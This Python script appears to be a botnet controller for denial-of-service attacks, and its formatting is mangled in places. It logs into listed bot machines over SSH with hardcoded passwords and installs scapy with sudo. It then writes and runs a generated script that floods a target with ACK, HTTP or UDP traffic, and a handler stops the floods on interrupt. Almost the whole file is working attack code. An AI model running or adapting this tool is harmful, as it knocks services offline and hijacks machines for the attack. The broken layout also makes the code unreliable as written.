import threading 
import time 
import signal 
import sys 
import paramiko

bots = [
{"host": "10.0.2.3", "user": "user1", "password": "abc123"},
{"host": "10.0.2.5", "user": "user2", "password": "abc123"},
]

target = "10.0.2.15"
port = 80 running = True selected = []

VECTOR_MENU = [
("ack", "ACK flood"),
("http", "HTTP flood"),
("udp", "UDP flood"),
]

VECTOR_BODY = {
"ack": '''def ack_worker():
pkt = IP(src=RandIP(), dst=TARGET) / TCP(sport=RandShort(), dport=PORT, flags="A") / Raw(b"LOL" * 1818)
send(pkt, loop=1, verbose=0) def ackflood():
workers = multiprocessing.cpu_count() for _ in range(workers):
p = multiprocessing.Process(target=ack_worker, daemon=True)
p.start()
''',
"http": '''def http_worker(): session = requests.Session() while True:
try:
session.get(URL, timeout=2) except Exception:
pass
def httpflood():
with ThreadPoolExecutor(max_workers=50) as executor: for _ in range(50):
executor.submit(http_worker)
''',
"udp": '''def udpflood():
sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM) payload = b"c" * 1818
while True: try:
 




''',
}
 
sock.sendto(payload, (TARGET, PORT)) except Exception:
pass
 



def choose_vectors(): global selected selected = []

print("\nAttack vectors:")
for i, (_, desc) in enumerate(VECTOR_MENU, 1): print(f"	{i}. {desc}")

n = int(input(f"\n Number of vectors (1-
{len(VECTOR_MENU)}): ").strip())
for i in range(n):
idx = int(input(f"Vector {i + 1}: ").strip()) selected.append(VECTOR_MENU[idx - 1][0])

def build_script(vectors): lines = [
"import threading", "import time",
 
"import requests", "import socket",
"import multiprocessing", "from scapy.all import *",
"from concurrent.futures import ThreadPoolExecutor", "",
f'TARGET = "{target}"',
f"PORT = {port}",
f'URL = "http://{target}:{port}/"', "",
]
for v in vectors: lines.append(VECTOR_BODY[v])
for v in vectors: lines.append(f"threading.Thread(target={v}flood,
daemon=True).start()")
lines += ["", "while True:", "	time.sleep(1)"] return "\n".join(lines)



def execute(bot): try:
client = paramiko.SSHClient()


client.set_missing_host_key_policy(paramiko.AutoAddPolicy()) client.connect(bot["host"], username=bot["user"],
password=bot["password"], timeout=10) script = build_script(selected)
cmd = f'''echo {bot['password']} | sudo -S apt update echo {bot['password']} | sudo -S apt install -y python3-scapy python3-requests
cat << 'EOF' > a.py
{script} EOF
echo {bot['password']} | sudo -S python3 a.py'''
 
client.exec_command(cmd) while running:
time.sleep(1) except Exception:
print("Error!")


def stop(bot): try:
client = paramiko.SSHClient()


client.set_missing_host_key_policy(paramiko.AutoAddPolicy()) client.connect(bot["host"], username=bot["user"],
password=bot["password"])
client.exec_command(f"echo {bot['password']} | sudo -S pkill -9 -f 'a.py'")
time.sleep(1) client.close()
except Exception: print("Error!")

def signal_handler(sig, frame): global running
running = False


threads = []
  for bot in bots:
  t = threading.Thread(target=stop, args=(bot,)) threads.append(t)
  t.start()
  for t in threads: t.join()

sys.exit(0)


def main():
  signal.signal(signal.SIGINT, signal_handler) choose_vectors(
  threads = []
  for bot in bots:
    t = threading.Thread(target=execute, args=(bot,)) threads.append(t)
    t.start()
  for t in threads: t.join()

  if  name == " main ": main()
